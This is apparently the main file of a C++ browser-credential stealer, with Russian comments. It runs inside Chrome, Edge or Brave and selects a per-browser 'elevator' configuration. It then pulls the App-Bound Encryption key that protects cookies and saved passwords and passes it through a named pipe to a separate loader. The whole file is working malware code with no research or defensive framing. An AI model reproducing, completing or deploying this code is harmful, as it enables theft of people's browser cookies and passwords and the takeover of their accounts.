#include <iostream>
#include "./src/dumper/dumper.h"
#include "./src/comm/comm.h"
#include "./src/utils/utils.h"

int main()
{
    // 1. Определяем, внутри какого браузера мы находимся
    auto browserConf = utils::getBrowserConfig();
    wstring path = browserConf.localState;

    // 2. Выбираем правильный конфиг (GUID и логика)
    dumper::BrowserElevatorConfig* targetConfig = &dumper::configs::chrome;

    if (browserConf.type == BrowserType::Edge) {
        targetConfig = &dumper::configs::edge;
    }
    else if (browserConf.type == BrowserType::Brave) {
        targetConfig = &dumper::configs::brave;
    }
    // else Chrome

    // 3. Получаем ключ, используя правильный конфиг
    PBYTE key = dumper::getAppBoundKey(*targetConfig, path);

    // 4. Отправляем в пайп
    if (!key) {
        // Если ключ не получен, просто выходим. Loader увидит пустой пайп.
        return -1;
    }

    auto pipe = comm::createPipe();
    if (comm::waitUntilConnected(pipe)) {
        comm::writeAppBoundKey(pipe, key);
    }

    // Важно: не забываем закрыть пайп (деструктор или явно, если нужно), 
    // но тут программа завершается, так что ОС закроет хендлы.
    return 0;
}